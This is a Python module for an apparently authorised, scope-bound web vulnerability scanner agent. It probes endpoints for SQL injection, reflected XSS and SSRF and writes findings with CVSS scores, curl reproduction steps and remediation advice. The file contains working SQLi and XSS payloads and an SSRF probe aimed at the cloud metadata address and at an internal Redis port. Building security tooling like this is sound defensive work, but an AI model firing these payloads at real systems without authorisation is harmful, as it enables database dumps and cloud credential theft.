"""
Wave 3: Web Application Vulnerability Specialist Agent.
Autonomously probes endpoints for SQL Injection, XSS, SSRF, and Command Injection.
Captures cryptographic evidence for every verified vulnerability using concurrent async probes.
"""

import asyncio
import json
from typing import List, Dict, Any, Optional
from urllib.parse import urlencode
import httpx
from agents.base_agent import BaseAgent
from core.schemas import ServiceEndpoint, VulnerabilityFinding, ConfidenceLevel, TargetScope
from core.evidence_vault import EvidenceVault
from core.llm_brain import AIBrain
from core.cvss_engine import CVSSEngine


class WebVulnAgent(BaseAgent):
    """Specialist agent targeting Web Application vulnerabilities (OWASP A03 / A07 / A10)."""

    def __init__(
        self,
        scope: TargetScope,
        vault: EvidenceVault,
        brain: AIBrain,
        transport: Optional[httpx.AsyncBaseTransport] = None
    ):
        super().__init__("WebVulnAgent", scope, vault, brain, transport=transport)
        self.semaphore = asyncio.Semaphore(10)

    async def _test_sqli_probe(self, client: httpx.AsyncClient, ep: ServiceEndpoint, param: str, payload: str) -> Optional[VulnerabilityFinding]:
        async with self.semaphore:
            probe_params = {param: payload}
            res = await self._send_request(
                client, ep.method, ep.url,
                params=probe_params if ep.method == "GET" else None,
                data=probe_params if ep.method == "POST" else None,
                timeout=3.0
            )
            if res is not None:
                if self.name not in ep.tested_by_agents:
                    ep.tested_by_agents.append(self.name)
                # Prohibit false positives on WAF challenge / block pages
                if any(k in res.text.lower() for k in ["just a moment...", "challenges.cloudflare.com", "cf-chl-widget", "attention required! | cloudflare"]):
                    return None

                analysis = await self.brain.analyze_vulnerability_hypothesis_async(
                    ep.url, param, payload, res.status_code, res.text, "SQLI"
                )
                if analysis["is_vulnerable"]:
                    encoded_url = f"{ep.url}?{urlencode(probe_params)}" if ep.method == "GET" else ep.url
                    evidence = self.record_finding_evidence(
                        method=ep.method,
                        url=encoded_url,
                        status_code=res.status_code,
                        payload=payload,
                        response_body=res.text,
                        headers=None if ep.method == "GET" else {"Content-Type": "application/x-www-form-urlencoded"},
                        request_body=None if ep.method == "GET" else urlencode(probe_params),
                    )
                    cvss = CVSSEngine.get_template_metrics("sqli")
                    return VulnerabilityFinding(
                        finding_id=f"VULN-SQLI-{abs(hash(ep.url + param)) % 1000:03d}",
                        title=f"SQL Injection in parameter '{param}'",
                        severity=cvss.severity,
                        category="INJECTION",
                        owasp_top10="A03:2021-Injection",
                        cwe_id="CWE-89",
                        affected_url=ep.url,
                        http_method=ep.method,
                        affected_parameter=param,
                        cvss=cvss,
                        confidence=ConfidenceLevel(analysis.get("confidence", "CERTAIN")),
                        description=f"Database engine error detected when injected with SQL metacharacters: {analysis['reasoning']}",
                        plain_english_summary="The website takes what you type in the search/input box and pastes it straight into the database query without checking it first. It's like asking a bank teller for your balance, but slipping in a fake note that commands the teller to hand over everyone's bank account numbers.",
                        where_is_the_flaw=f"Endpoint '{ep.method} {ep.url}' at parameter '{param}'. The backend uses string concatenation (e.g. query = 'SELECT ... ' + user_input) instead of parameterized queries.",
                        how_attacker_exploits="1. Attacker sends a single quote (') to break the query syntax.\n2. Injects an unconditional SQL command (e.g. ' OR 1=1 --).\n3. Uses UNION SELECT or automated tools to dump entire database tables (users, passwords, credit cards).",
                        real_world_impact="Mass Data Breach: Total unauthorized dump of customer passwords, confidential records, and potential remote control over the database server.",
                        reproduction_steps=[
                            f"Send {ep.method} request to {ep.url}",
                            f"Inject payload '{payload}' into parameter '{param}'",
                            "Observe database error disclosure or record bypass in the response"
                        ],
                        kali_manual_verification=f"""# Step 1: In Kali Linux Terminal, test injection with metacharacter probe:
curl -v -i -X {ep.method} '{ep.url}?{param}=1%27'

# Step 2: Observe response body for database engine error signatures:
# - SQLite: "sqlite3.OperationalError"
# - MySQL: "error in your SQL syntax"
# - PostgreSQL: "psycopg2.OperationalError" or "syntax error at or near"

# Step 3: Confirm with differential boolean queries:
curl -s -i -X {ep.method} '{ep.url}?{param}=1%27%20OR%201=1%20--' > /tmp/sqli_true.html
curl -s -i -X {ep.method} '{ep.url}?{param}=1%27%20AND%201=2%20--' > /tmp/sqli_false.html
diff -u /tmp/sqli_true.html /tmp/sqli_false.html""",
                        evidence=evidence,
                        remediation_advice="Adopt parameterized queries / prepared statements (e.g. SQLAlchemy, PDO, ORM bind variables) and strictly avoid dynamic string concatenation in SQL queries.",
                        remediation_code_sample="""# Secure Implementation (SQLAlchemy parameterized):
stmt = select(User).where(User.username == param_username)
result = await session.execute(stmt)""",
                        discovered_by_agent=self.name,
                        reasoning_mode=analysis.get("reasoning_mode", "heuristic"),
                        llm_provider=analysis.get("llm_provider"),
                        llm_model=analysis.get("llm_model"),
                        verified_by_gate=False
                    )
            return None

    async def _test_xss_probe(self, client: httpx.AsyncClient, ep: ServiceEndpoint, param: str, payload: str) -> Optional[VulnerabilityFinding]:
        async with self.semaphore:
            probe_params = {param: payload}
            res = await self._send_request(
                client, ep.method, ep.url,
                params=probe_params if ep.method == "GET" else None,
                data=probe_params if ep.method == "POST" else None,
                timeout=3.0
            )
            if res is not None:
                if self.name not in ep.tested_by_agents:
                    ep.tested_by_agents.append(self.name)
                # Prohibit XSS on WAF challenge / block pages
                if any(k in res.text.lower() for k in ["just a moment...", "challenges.cloudflare.com", "cf-chl-widget", "attention required! | cloudflare"]):
                    return None

                # Prohibit XSS on non-HTML responses (browsers do not execute scripts in application/json)
                c_type = res.headers.get("content-type", "").lower()
                if "application/json" in c_type or "application/pdf" in c_type or "image/" in c_type:
                    return None

                # Must be reflected raw and unescaped (if &lt;script&gt; is returned, it is safe and sanitized)
                if payload not in res.text:
                    return None

                analysis = await self.brain.analyze_vulnerability_hypothesis_async(
                    ep.url, param, payload, res.status_code, res.text, "XSS"
                )
                if analysis["is_vulnerable"]:
                    encoded_url = f"{ep.url}?{urlencode(probe_params)}" if ep.method == "GET" else ep.url
                    evidence = self.record_finding_evidence(
                        method=ep.method,
                        url=encoded_url,
                        status_code=res.status_code,
                        payload=payload,
                        response_body=res.text,
                        headers=None if ep.method == "GET" else {"Content-Type": "application/x-www-form-urlencoded"},
                        request_body=None if ep.method == "GET" else urlencode(probe_params),
                    )
                    cvss = CVSSEngine.get_template_metrics("xss")
                    return VulnerabilityFinding(
                        finding_id=f"VULN-XSS-{abs(hash(ep.url + param)) % 1000:03d}",
                        title=f"Reflected Cross-Site Scripting (XSS) in '{param}'",
                        severity=cvss.severity,
                        category="XSS",
                        owasp_top10="A03:2021-Injection",
                        cwe_id="CWE-79",
                        affected_url=ep.url,
                        http_method=ep.method,
                        affected_parameter=param,
                        cvss=cvss,
                        confidence=ConfidenceLevel(analysis.get("confidence", "CERTAIN")),
                        description="User-supplied payload is reflected directly into HTML output without contextual sanitization or entity encoding.",
                        plain_english_summary="The website takes what you type and echoes it straight onto the web page without filtering. This allows an attacker to inject hidden JavaScript code that runs inside another user's browser when they open a link.",
                        where_is_the_flaw=f"Endpoint '{ep.method} {ep.url}' at parameter '{param}'. The server template renders the parameter directly into HTML without escaping dangerous characters like <, >, or quotes.",
                        how_attacker_exploits="1. Attacker crafts a malicious URL containing a JavaScript payload.\n2. Sends the link to a victim (via email or chat).\n3. When the victim clicks, the script runs in their session, silently stealing their login cookies or redirecting them to a fake phishing portal.",
                        real_world_impact="Account Takeover: Session cookie theft, keystroke logging, and unauthorized actions taken under the victim's identity.",
                        reproduction_steps=[
                            f"Open target URL with '{param}' assigned payload",
                            "Verify raw script tag reflection inside browser document DOM"
                        ],
                        kali_manual_verification=f"""# Step 1: In Kali Linux Terminal, verify unescaped reflection:
curl -s -i -X {ep.method} '{ep.url}?{param}=%3Cscript%3Ealert(%27VAPT_XSS_PROBE%27)%3C/script%3E' | grep -i "<script>alert('VAPT_XSS_PROBE')</script>"

# Step 2: Open Chromium / Firefox in Kali Linux:
# Navigate directly to: {ep.url}?{param}=<script>alert(document.domain)</script>

# Step 3: Open Browser DevTools (F12 -> Elements tab):
# Verify that the script element is parsed directly as an active DOM node, not as encoded text (&lt;script&gt;).""",
                        evidence=evidence,
                        remediation_advice="Apply contextual HTML entity encoding (e.g., html.escape in Python, DOMPurify on frontend) and deploy a strict Content Security Policy (CSP).",
                        remediation_code_sample="""# Secure Implementation (HTML Escaping):
import html
safe_input = html.escape(user_input)""",
                        discovered_by_agent=self.name,
                        reasoning_mode=analysis.get("reasoning_mode", "heuristic"),
                        llm_provider=analysis.get("llm_provider"),
                        llm_model=analysis.get("llm_model"),
                        verified_by_gate=False
                    )
            return None

    async def _test_blind_boolean_sqli(self, client: httpx.AsyncClient, ep: ServiceEndpoint, param: str) -> Optional[VulnerabilityFinding]:
        """
        Real 4-request stability-checked boolean-differential blind SQLi probe:
          - Baseline (non-existent benign token) must match FALSE predicate response.
          - Two distinct TRUE predicates must match each other.
          - TRUE response must differ from FALSE response.
          - Pure reflection/echo of the payload string is rejected.
        """
        async with self.semaphore:
            base_val = "vapt_benign_probe_9917"
            true1_val = "1' AND '1'='1"
            true2_val = "1' AND '2'='2"
            false_val = "1' AND '1'='2"

            async def _fetch(val: str) -> Optional[httpx.Response]:
                p_dict = {param: val}
                return await self._send_request(
                    client,
                    ep.method,
                    ep.url,
                    params=p_dict if ep.method == "GET" else None,
                    data=p_dict if ep.method == "POST" else None,
                    timeout=3.0,
                )

            b_res, t1_res, t2_res, f_res = await asyncio.gather(
                _fetch(base_val), _fetch(true1_val), _fetch(true2_val), _fetch(false_val)
            )
            if not all(r is not None and r.status_code == 200 for r in (b_res, t1_res, t2_res, f_res)):
                return None

            if self.name not in ep.tested_by_agents:
                ep.tested_by_agents.append(self.name)

            # Reject WAF challenges or SPA catch-all shells
            combined_lower = (b_res.text + t1_res.text + f_res.text).lower()
            if any(k in combined_lower for k in [
                "just a moment...", "challenges.cloudflare.com", "cf-chl-widget",
                "create-react-app", '<div id="root"', '<div id="app"',
            ]):
                return None

            # Reject echo/search APIs that simply reflect input back
            if (
                base_val in b_res.text
                or true1_val in t1_res.text
                or "and '1'='1" in t1_res.text.lower()
                or "and '1'='2" in f_res.text.lower()
            ):
                return None

            b_txt = b_res.text.strip()
            t1_txt = t1_res.text.strip()
            t2_txt = t2_res.text.strip()
            f_txt = f_res.text.strip()

            baseline_matches_false = (b_txt == f_txt)
            true_matches_true2 = (t1_txt == t2_txt)
            true_differs_from_false = (t1_txt != f_txt)

            if not (baseline_matches_false and true_matches_true2 and true_differs_from_false):
                return None

            diff_proof = json.dumps({
                "blind_boolean_diff": True,
                "parameter": param,
                "baseline_value": base_val,
                "true_payload_1": true1_val,
                "true_payload_2": true2_val,
                "false_payload": false_val,
                "baseline_matches_false": True,
                "true_matches_true2": True,
                "true_differs_from_false": True,
                "baseline_sample": b_txt[:200],
                "true_sample": t1_txt[:200],
                "false_sample": f_txt[:200],
            })
            encoded_url = f"{ep.url}?{urlencode({param: true1_val})}" if ep.method == "GET" else ep.url
            evidence = self.record_finding_evidence(
                method=ep.method,
                url=encoded_url,
                status_code=t1_res.status_code,
                payload=f"TRUE: {true1_val} | FALSE: {false_val}",
                response_body=diff_proof,
                headers=None if ep.method == "GET" else {"Content-Type": "application/x-www-form-urlencoded"},
                request_body=None if ep.method == "GET" else urlencode({param: true1_val}),
            )
            cvss = CVSSEngine.get_template_metrics("sqli")
            return VulnerabilityFinding(
                finding_id=f"VULN-BSQLI-{abs(hash(ep.url + param)) % 1000:03d}",
                title=f"Boolean-Based Blind SQL Injection in parameter '{param}'",
                severity=cvss.severity,
                category="INJECTION",
                owasp_top10="A03:2021-Injection",
                cwe_id="CWE-89",
                affected_url=ep.url,
                http_method=ep.method,
                affected_parameter=param,
                cvss=cvss,
                confidence=ConfidenceLevel.FIRM,
                description="Boolean-differential SQL injection confirmed across 4 stability probes: two distinct TRUE predicates returned identical responses differing from both FALSE and benign baseline responses.",
                plain_english_summary="Even though the site hides database errors, it silently behaves differently when a true vs. false SQL condition is injected, letting an attacker extract database contents one bit at a time.",
                where_is_the_flaw=f"Endpoint '{ep.method} {ep.url}' at parameter '{param}'. User input alters SQL boolean evaluation.",
                how_attacker_exploits="1. Attacker sends TRUE (`1' AND '1'='1`) and FALSE (`1' AND '1'='2`) SQL predicates.\n2. Observes deterministic response differences.\n3. Uses binary search predicates (e.g., `SUBSTRING(password,1,1)='a'`) to extract data character-by-character.",
                real_world_impact="Data Exfiltration: Complete extraction of database contents despite suppressed error messages.",
                reproduction_steps=[
                    f"Send baseline request with {param}={base_val}",
                    f"Send TRUE request with {param}={true1_val} and confirm match with {param}={true2_val}",
                    f"Send FALSE request with {param}={false_val} and confirm match with baseline while differing from TRUE",
                ],
                kali_manual_verification=f"""# Compare TRUE vs FALSE boolean SQLi responses in Kali Linux:
curl -s '{ep.url}?{param}=1%27%20AND%20%271%27=%271' > /tmp/bsqli_true.txt
curl -s '{ep.url}?{param}=1%27%20AND%20%271%27=%272' > /tmp/bsqli_false.txt
diff -u /tmp/bsqli_true.txt /tmp/bsqli_false.txt""",
                evidence=evidence,
                remediation_advice="Use parameterized queries / prepared statements for all database access.",
                remediation_code_sample="stmt = select(Item).where(Item.name == user_input)",
                discovered_by_agent=self.name,
                reasoning_mode="heuristic",
                verified_by_gate=False,
            )

    async def execute(self, endpoints: List[ServiceEndpoint]) -> List[VulnerabilityFinding]:
        findings: List[VulnerabilityFinding] = []
        tasks = []

        async with self.get_client(timeout=4.0) as client:
            for ep in endpoints:
                if ep.surface_category == "STATIC":
                    continue

                sqli_payloads = ["' OR '1'='1", "admin' --", "1' UNION SELECT 1, 'vapt_sqli_probe_extract', 3 --"]
                params_to_test = ep.parameters if ep.parameters else ["id", "q", "query", "user", "name"]

                for p in params_to_test[:3]:
                    for payload in sqli_payloads:
                        tasks.append(self._test_sqli_probe(client, ep, p, payload))
                    tasks.append(self._test_blind_boolean_sqli(client, ep, p))

                xss_payloads = ["<script>alert('VAPT_XSS_PROBE')</script>", "\"><img src=x onerror=alert(1)>"]
                for p in params_to_test[:3]:
                    for payload in xss_payloads:
                        tasks.append(self._test_xss_probe(client, ep, p, payload))

                # SSRF check
                if any(k in ep.url.lower() for k in ["fetch", "proxy", "image", "load"]) or "url" in ep.parameters:
                    ssrf_payload = "http://169.254.169.254/latest/meta-data/"
                    probe_params = {"url": ssrf_payload}
                    res = await self._send_request(client, ep.method, ep.url, params=probe_params, timeout=3.0)
                    if res is not None:
                        if self.name not in ep.tested_by_agents:
                            ep.tested_by_agents.append(self.name)
                        # Reject WAF challenge pages or block pages
                        if any(k in res.text.lower() for k in ["just a moment...", "challenges.cloudflare.com", "cf-chl-widget", "attention required! | cloudflare"]):
                            continue

                        # Reject false positives: unhydrated SPA catch-all shell is not cloud metadata
                        is_spa_shell = any(k in res.text.lower() for k in ["create-react-app", "<div id=\"root\"", "<div id=\"app\"", "content=\"web site created"])
                        if is_spa_shell:
                            continue

                        analysis = await self.brain.analyze_vulnerability_hypothesis_async(
                            ep.url, "url", ssrf_payload, res.status_code, res.text, "SSRF"
                        )
                        if analysis["is_vulnerable"]:
                            evidence = self.record_finding_evidence(
                                method=ep.method,
                                url=f"{ep.url}?{urlencode(probe_params)}",
                                status_code=res.status_code,
                                payload=ssrf_payload,
                                response_body=res.text
                            )
                            cvss = CVSSEngine.get_template_metrics("ssrf")
                            findings.append(VulnerabilityFinding(
                                finding_id=f"VULN-SSRF-{len(findings)+1:03d}",
                                title="Server-Side Request Forgery (SSRF) to Cloud Metadata",
                                severity=cvss.severity,
                                category="SSRF",
                                owasp_top10="A10:2021-Server-Side Request Forgery",
                                cwe_id="CWE-918",
                                affected_url=ep.url,
                                http_method=ep.method,
                                affected_parameter="url",
                                cvss=cvss,
                                confidence=ConfidenceLevel(analysis.get("confidence", "CERTAIN")),
                                description="The server accepts arbitrary external URLs and queries them from within the trusted backend network boundary.",
                                plain_english_summary="The web server acts as an obedient proxy for the attacker. If the attacker tells it to fetch an address, it will fetch it—even if that address is a secret internal cloud management server that normal internet users can't reach.",
                                where_is_the_flaw=f"Endpoint '{ep.method} {ep.url}' at parameter 'url'. The server makes HTTP requests to user-supplied web addresses without restricting internal private IP spaces.",
                                how_attacker_exploits="1. Attacker sets the 'url' parameter to 'http://169.254.169.254/latest/meta-data/'.\n2. The server queries the internal AWS/GCP instance metadata endpoint on behalf of the attacker.\n3. The response contains temporary IAM admin credentials, secret keys, and internal network IP lists.",
                                real_world_impact="Cloud Infrastructure Takeover: Exposure of cloud IAM keys, unauthorized access to private databases, and lateral movement across the entire virtual network.",
                                reproduction_steps=[
                                    f"Request endpoint specifying cloud metadata destination",
                                    "Inspect response containing cloud IAM or instance credentials"
                                ],
                                kali_manual_verification=f"""# Step 1: In Kali Linux Terminal, probe cloud instance metadata endpoint:
curl -v -s -i -X {ep.method} '{ep.url}?url=http://169.254.169.254/latest/meta-data/'

# Step 2: Confirm response contains genuine cloud metadata tokens:
# - AWS: "ami-id", "instance-id", "security-credentials"
# - GCP: "computeMetadata/v1", "project-id"
# - Azure: "vmId", "subscriptionId"

# Step 3: Test internal loopback service access:
curl -s -i -X {ep.method} '{ep.url}?url=http://127.0.0.1:6379' # Redis ping test""",
                                evidence=evidence,
                                remediation_advice="Implement strict URL allowlisting, block private IP address spaces, and enforce IMDSv2 token authentication.",
                                remediation_code_sample="""# Secure Implementation (IP Range Validation):
import ipaddress
ip = ipaddress.ip_address(resolved_ip)
if ip.is_private or ip.is_loopback:
    raise SecurityException("Internal IP access denied")""",
                                discovered_by_agent=self.name,
                                reasoning_mode=analysis.get("reasoning_mode", "heuristic"),
                                llm_provider=analysis.get("llm_provider"),
                                llm_model=analysis.get("llm_model"),
                                verified_by_gate=False
                            ))
                            ep.tested_vectors.append("SSRF")

            # Run all probe tasks concurrently
            probe_results = await asyncio.gather(*tasks, return_exceptions=True)
            for res in probe_results:
                if isinstance(res, VulnerabilityFinding):
                    findings.append(res)

        return findings
